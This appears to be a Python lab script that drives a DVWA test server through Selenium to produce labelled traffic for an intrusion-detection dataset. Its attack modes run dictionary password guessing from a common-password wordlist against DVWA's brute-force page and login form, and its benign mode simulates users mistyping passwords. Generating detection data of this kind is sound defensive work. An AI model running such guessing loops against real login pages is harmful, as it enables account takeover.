#!/usr/bin/env python3
"""CIC-IDS2017 #90 lab: password guessing against DVWA through Selenium (lab host only).
attack        : DVWA Brute Force page (GET /vulnerabilities/brute/?username=&password=&Login=Login), 80 guesses then the right one
attack-login  : DVWA login form (POST /login.php username/password/Login/user_token), 40 guesses then the right one
benign        : three people log in at human pace, with typos, on login.php and on the brute-force page
"""
import os, sys, time
sys.path.insert(0, "/lab")
from dvwa_selenium import Dvwa

MODE = os.environ.get("MODE", "attack")
WORDS = ["123456", "12345", "123456789", "qwerty", "abc123", "111111", "1234567", "iloveyou", "adobe123", "123123",
         "admin", "1234567890", "letmein", "photoshop", "1234", "monkey", "shadow", "sunshine", "12345678", "princess",
         "azerty", "trustno1", "000000", "dragon", "baseball", "football", "master", "michael", "superman", "batman",
         "qwerty123", "welcome", "login", "passw0rd", "starwars", "hello", "freedom", "whatever", "qazwsx", "ninja",
         "mustang", "access", "flower", "hottie", "loveme", "zaq1zaq1", "solo", "secret", "pepper", "jordan",
         "harley", "ranger", "buster", "thomas", "tigger", "robert", "soccer", "hockey", "killer", "george",
         "andrew", "charlie", "jennifer", "hunter", "joshua", "maggie", "daniel", "summer", "ashley", "matrix",
         "cheese", "computer", "corvette", "amanda", "biteme", "jessica", "pussycat", "121212", "test", "guest"]
time.sleep(2)
b = Dvwa()
b.setup()
if MODE == "attack":
    for w in WORDS[:80] + ["password"]:
        b.go("/vulnerabilities/brute/"); b.fill("username", "admin"); b.fill("password", w); b.click("Login")
        time.sleep(1)
elif MODE == "attack-login":
    b.logout()
    for w in WORDS[:40] + ["password"]:
        b.go("/login.php"); b.fill("username", "admin"); b.fill("password", w); b.click("Login")
        time.sleep(1)
elif MODE == "benign":
    # person 1 (already logged in by setup) uses the brute page: two typos then the right password, typing pace
    b.go("/instructions.php"); time.sleep(4)
    for w in ["pasword", "Password", "password"]:
        b.go("/vulnerabilities/brute/"); b.fill("username", "admin"); b.fill("password", w); b.click("Login"); time.sleep(7)
    b.logout(); time.sleep(5)
    # person 2 logs in with one typo
    for w in ["charlie", "letmein"]:
        b.login("pablo", w); time.sleep(6)
    b.go("/about.php"); time.sleep(5); b.logout(); time.sleep(8)
    # person 3 logs in with three typos (caps lock, then two misspellings)
    for w in ["ABC123", "abc12", "abc1234", "abc123"]:
        b.login("gordonb", w); time.sleep(6)
    b.go("/vulnerabilities/brute/"); b.fill("username", "gordonb"); b.fill("password", "abc123"); b.click("Login"); time.sleep(3)
    b.go("/index.php")
else:
    b.quit(); sys.exit("unknown mode " + MODE)
b.quit()
print("done", MODE)
